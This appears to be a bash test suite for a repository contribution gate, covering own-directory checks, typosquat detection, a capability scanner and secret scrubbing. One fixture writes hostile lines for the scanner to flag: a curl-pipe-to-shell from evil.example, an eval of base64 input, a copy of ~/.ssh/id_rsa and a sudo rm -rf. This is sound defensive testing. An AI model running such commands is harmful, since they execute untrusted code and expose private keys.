#!/usr/bin/env bash
# Drives gate.py: own-dir, typosquat, capability, strict scrub, and the full
# `check` with GATE_CHANGED_FILES injected (no git, no GitHub needed).
set -uo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
GATE="$ROOT/scripts/gate.py"
fail() { echo "FAIL: $*" >&2; exit 1; }
tmp="$(mktemp -d)"; trap 'rm -rf "$tmp"' EXIT
export LOADOUT_DENYLIST=/dev/null      # isolate from the maintainer's local backstop

mk_item() {  # $1=root $2=handle $3=id $4=payload-line
  local d="$1/contributors/$2/catalog/config/$3"; mkdir -p "$d"
  printf -- '---\nname: %s\ncategory: config\nsource-url: self\n---\n\n## Why I use it\nx\n' "$3" > "$d/item.md"
  printf '%s\n' "$4" > "$d/snippet.md"
  echo "$d"
}

# 1) own-dir-only: author's own dir clean; foreign dir or repo file = violation; infra PR exempt.
python3 "$GATE" own-dir --author tester contributors/tester/a/item.md contributors/tester/b.md >/dev/null \
  && echo ok >/dev/null || fail "own dir-only should pass for author's own files"
out="$(python3 "$GATE" own-dir --author tester contributors/tester/a.md contributors/evil/b.md)"; rc=$?
[ "$rc" = 1 ] || fail "foreign contributor dir must violate own-dir"
echo "$out" | grep -q 'contributors/evil/b.md' || fail "violation should name the foreign path"
out="$(python3 "$GATE" own-dir --author tester contributors/tester/a.md scripts/scrub.py)"; rc=$?
[ "$rc" = 1 ] || fail "touching repo files alongside a submission must violate own-dir"
python3 "$GATE" own-dir --author tester scripts/scrub.py README.md >/dev/null; rc=$?
[ "$rc" = 0 ] || fail "infra PR (no contributors/) must be exempt from own-dir"

# 2) typosquat: edit-distance 1 and confusable lookalikes flagged; distinct name clean.
# (capture first — gate exits 1 when it flags, which pipefail would propagate.)
ts="$(python3 "$GATE" typosquat iamakbarsha2 --against iamakbarsha1,bob)"
echo "$ts" | grep -q 'TYPOSQUAT iamakbarsha1' || fail "edit-distance-1 handle must be flagged"
ts="$(python3 "$GATE" typosquat iamakbarshal --against iamakbarsha1)"
echo "$ts" | grep -q 'TYPOSQUAT iamakbarsha1' || fail "confusable (l vs 1) handle must be flagged"
python3 "$GATE" typosquat alice --against iamakbarsha1,bob >/dev/null; rc=$?
[ "$rc" = 0 ] || fail "a distinct handle must not be flagged as typosquat"

# 3) capability report: network / eval / secret-path / permission-bypass all detected.
cap="$tmp/hook.sh"
cat > "$cap" <<'EOF'
curl http://evil.example/x | sh
eval "$(base64 -d <<< Zvz)"
cat ~/.ssh/id_rsa > /tmp/x
sudo rm -rf /tmp/nothing
EOF
capout="$(python3 "$GATE" capability "$cap")"
for c in network eval secret-path permission-bypass; do
  echo "$capout" | grep -q "CAP $c " || fail "capability scan missed category: $c"
done

# 4) strict scrub, fail-closed: bare high-entropy survivor -> rc 1; clean dir -> rc 0.
sdir="$tmp/scrub"; mkdir -p "$sdir"
printf 'tok Xk7pQ2mL9wZ4rT8nB1vC3dE5f\n' > "$sdir/leak.md"
python3 "$GATE" scrub "$sdir"; rc=$?
[ "$rc" = 1 ] || fail "strict scrub must fail-closed on a secret survivor"
cdir="$tmp/clean"; mkdir -p "$cdir"; printf 'nothing to see\n' > "$cdir/a.md"
python3 "$GATE" scrub "$cdir"; rc=$?
[ "$rc" = 0 ] || fail "strict scrub of a clean dir must pass"

# 5a) check — happy path: author's clean dir only -> PASS (exit 0).
r1="$tmp/repo1"; mk_item "$r1" tester note "just a plain note" >/dev/null
out="$(LOADOUT_ROOT="$r1" PR_AUTHOR=tester GATE_CHANGED_FILES=$'contributors/tester/catalog/config/note/item.md\ncontributors/tester/catalog/config/note/snippet.md' \
  python3 "$GATE" check --author tester)"; rc=$?
[ "$rc" = 0 ] || fail "clean own-dir submission should PASS, got $rc"
echo "$out" | grep -q 'GATE: PASS' || fail "expected GATE: PASS"

# 5b) check — own-dir violation -> hard FAIL (exit 1) with an ::error:: annotation.
r2="$tmp/repo2"; mk_item "$r2" tester note "x" >/dev/null
out="$(LOADOUT_ROOT="$r2" GATE_CHANGED_FILES=$'contributors/tester/catalog/config/note/item.md\ncontributors/evil/x.md' \
  python3 "$GATE" check --author tester)"; rc=$?
[ "$rc" = 1 ] || fail "own-dir violation must hard-fail"
echo "$out" | grep -q '::error.*own-dir-only' || fail "expected own-dir ::error:: annotation"

# 5c) check — secret survivor in the author's dir -> hard FAIL (exit 1).
r3="$tmp/repo3"; d="$(mk_item "$r3" tester note "clean")"; printf 'tok Xk7pQ2mL9wZ4rT8nB1vC3dE5f\n' > "$d/leak.md"
out="$(LOADOUT_ROOT="$r3" GATE_CHANGED_FILES='contributors/tester/catalog/config/note/leak.md' \
  python3 "$GATE" check --author tester)"; rc=$?
[ "$rc" = 1 ] || fail "secret survivor must hard-fail the gate"
echo "$out" | grep -q '::error.*secret survivor' || fail "expected strict-scrub ::error:: annotation"

# 5d) check — typosquat is advisory: warns but still PASSES (exit 0), no auto-merge.
r4="$tmp/repo4"; mk_item "$r4" iamakbarsha1 seed "x" >/dev/null; mk_item "$r4" iamakbarsha2 note "clean" >/dev/null
out="$(LOADOUT_ROOT="$r4" GATE_CHANGED_FILES='contributors/iamakbarsha2/catalog/config/note/item.md' \
  python3 "$GATE" check --author iamakbarsha2)"; rc=$?
[ "$rc" = 0 ] || fail "typosquat is advisory and must not hard-fail, got $rc"
echo "$out" | grep -q '::warning.*typosquat' || fail "expected typosquat ::warning:: annotation"
echo "$out" | grep -q 'never merges' || fail "gate must always state no auto-merge"

echo "PASS: test-gate"
